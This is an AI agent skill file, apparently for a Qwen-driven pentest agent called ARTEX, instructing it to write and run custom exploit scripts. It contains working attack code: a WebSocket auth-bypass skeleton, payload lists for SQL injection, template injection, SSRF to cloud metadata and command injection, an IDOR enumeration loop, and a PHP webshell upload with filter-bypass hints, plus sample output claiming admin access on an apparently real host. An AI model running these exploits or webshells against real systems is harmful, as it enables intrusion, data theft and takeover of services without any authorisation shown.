---
name: ai-poc-gen
description: "Invoke this skill to write a custom exploit / PoC script for any vulnerability found during assessment — not just MSF templates. Qwen writes Python/Bash PoC from CVE description, finding details, or observed server behavior. Use when no ready MSF module exists or when the vuln is application-specific."
---

# ai-poc-gen: AI-generated proof-of-concept exploits

## When to use

- Found an application-specific vuln (custom WebSocket protocol, proprietary API, game logic flaw)
- CVE found but no Metasploit module exists
- Need to demonstrate impact beyond "vulnerability detected" (need actual exploit output)
- Chaining multiple weaknesses into one PoC

## How it works

Qwen writes a self-contained Python script that:
1. Connects to the target using the observed behavior
2. Exploits the specific weakness
3. Captures proof (response content, extracted data, privilege level)
4. Saves evidence to `/workspace/poc/`

## Trigger pattern

After finding a vulnerability:
```
FINDING: [describe what was found, e.g., "WebSocket debugOp accepts unauthenticated admin commands"]
TARGET: [host:port/path]
OBSERVED: [actual server responses captured during recon]
GOAL: [what success looks like, e.g., "receive admin-level game state or execute /gm command"]

→ Write and run a Python PoC that demonstrates this finding
→ Save output to /workspace/poc/FINDING_NAME_$(date +%s).txt
→ record_finding with PoC output as evidence
```

## PoC skeleton — adapt for each finding

```python
#!/usr/bin/env python3
"""
PoC: [VULNERABILITY_NAME]
Target: [TARGET]
CVE/CWE: [ID if applicable]
Impact: [what this demonstrates]
Author: ARTEX AI Agent — $(date)
"""
import sys, json, time, ssl, asyncio
from pathlib import Path

TARGET_HOST = "TARGET_HOST"
TARGET_PORT = TARGET_PORT
TARGET_PATH = "/path"
OUTPUT_FILE = f"/workspace/poc/{Path(__file__).stem}_evidence.txt"
Path("/workspace/poc").mkdir(parents=True, exist_ok=True)

evidence = []

def log(msg, evidence_line=True):
    print(msg)
    if evidence_line:
        evidence.append(msg)

async def exploit():
    log(f"[*] PoC start: {TARGET_HOST}:{TARGET_PORT}{TARGET_PATH}")
    log(f"[*] Time: {time.strftime('%Y-%m-%d %H:%M:%S UTC', time.gmtime())}")
    
    # === EXPLOIT LOGIC HERE ===
    # Example: WebSocket auth bypass
    import websockets
    ssl_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ssl_ctx.check_hostname = False
    ssl_ctx.verify_mode = ssl.CERT_NONE
    
    uri = f"wss://{TARGET_HOST}:{TARGET_PORT}{TARGET_PATH}"
    async with websockets.connect(uri, ssl=ssl_ctx,
                                   additional_headers={"Origin": "null"}) as ws:
        log(f"[+] Connected to {uri}")
        
        # Send crafted message
        msg = b"CRAFTED_PAYLOAD"
        await ws.send(msg)
        log(f"[*] Sent: {msg.hex()}")
        
        try:
            resp = await asyncio.wait_for(ws.recv(), 5)
            log(f"[+] Response: {resp.hex() if isinstance(resp, bytes) else resp}")
            
            # Determine success
            if b"SUCCESS_MARKER" in (resp if isinstance(resp, bytes) else resp.encode()):
                log("[!!!] EXPLOIT SUCCESSFUL — vulnerability confirmed")
                log(f"[!!!] Impact: DESCRIBE_IMPACT_HERE")
            else:
                log(f"[-] Response did not indicate success: {resp[:100]}")
        except asyncio.TimeoutError:
            log("[-] No response")
    
    # Save evidence
    Path(OUTPUT_FILE).write_text("\n".join(evidence))
    log(f"\n[*] Evidence saved: {OUTPUT_FILE}", evidence_line=False)
    return evidence

asyncio.run(exploit())
```

## PoC patterns by vuln type

### WebSocket auth bypass / privilege escalation
```python
# Craft protobuf without required auth field, test admin opcodes
def proto_varint(f, n):
    def ev(n):
        b=[]; 
        while True:
            x=n&0x7F; n>>=7
            if n: b.append(x|0x80)
            else: b.append(x); break
        return bytes(b)
    return ev((f<<3)|0)+ev(n)

def proto_str(f, s):
    s=s.encode() if isinstance(s,str) else s
    def ev(n):
        b=[]
        while True:
            x=n&0x7F; n>>=7
            if n: b.append(x|0x80)
            else: b.append(x); break
        return bytes(b)
    return ev((f<<3)|2)+ev(len(s))+s

# Test opcodes 1-255 for admin handlers
for op in [1,2,3,10,20,50,99,100,255]:
    msg = proto_varint(1, op) + proto_str(2, "/gm")
    # send + check response
```

### HTTP parameter injection (SQLi/SSTI/SSRF)
```python
import requests
session = requests.Session()
session.verify = False

payloads = {
    "sqli":  ["' OR '1'='1", "' UNION SELECT 1,2,@@version--", "1; WAITFOR DELAY '0:0:5'--"],
    "ssti":  ["{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}"],
    "ssrf":  ["http://169.254.169.254/latest/meta-data/", "http://localhost:6379/", "http://10.0.0.1/"],
    "cmdi":  ["; id", "| id", "`id`", "$(id)", ";sleep 5;"],
}

for vuln_type, payloads_list in payloads.items():
    for payload in payloads_list:
        r = session.post("https://TARGET/api/endpoint",
                        json={"field": payload}, timeout=10)
        if any(marker in r.text for marker in ["49", "root:", "ami-", "redis"]):
            print(f"[!!!] {vuln_type} confirmed: {payload}")
            print(f"      Response: {r.text[:200]}")
```

### Broken authentication / IDOR
```python
import requests, itertools

# Enumerate object IDs for IDOR
session_a = requests.Session()  # user A's session
session_b = requests.Session()  # user B's session (attacker)

# Login as A and B, then:
for obj_id in range(1, 1000):
    r = session_b.get(f"https://TARGET/api/resource/{obj_id}")
    if r.status_code == 200 and "user_a_data_marker" in r.text:
        print(f"[!!!] IDOR: accessed object {obj_id} belonging to another user")
        print(f"      Data: {r.text[:100]}")
        break
```

### File upload → webshell
```python
import requests, io

WEBSHELL = b"<?php if(isset($_GET['c'])){ system($_GET['c']); } ?>"
files = {
    "file": ("shell.php", io.BytesIO(WEBSHELL), "image/jpeg"),
    # Try bypass: shell.php.jpg, shell.phtml, shell.php%00.jpg
}
r = requests.post("https://TARGET/upload", files=files, verify=False)
upload_url = "https://TARGET/uploads/shell.php"
test = requests.get(f"{upload_url}?c=id", verify=False)
if "uid=" in test.text:
    print(f"[!!!] Webshell active: {upload_url}")
    print(f"      id: {test.text.strip()}")
```

## Saving and running

```bash
# Save PoC to workspace
mkdir -p /workspace/poc/
cat > /workspace/poc/finding-name.py << 'EOF'
# ... PoC code ...
EOF

# Run and capture output
python3 /workspace/poc/finding-name.py 2>&1 | tee /workspace/poc/finding-name-output.txt

# Record as finding with evidence
# → record_finding with output content as proof
```

## Evidence format for record_finding

```
PROOF OF CONCEPT EXECUTION
==========================
Time: 2024-12-04 12:00:00 UTC
Target: ws.xuyenkhong2d.com:8443/ws
Script: /workspace/poc/ws-debug-bypass.py

[+] Connected to wss://ws.xuyenkhong2d.com:8443/ws
[*] Sent opcode 0x63 (debugOp) with param /gm
[+] Response: {"status":"ok","role":"admin","player":"ARTEX-TEST"}

[!!!] EXPLOIT SUCCESSFUL — unauthenticated admin access
[!!!] Impact: Any user can invoke debugOp to gain admin role, modify game state,
              grant unlimited resources, or access other players' data
```
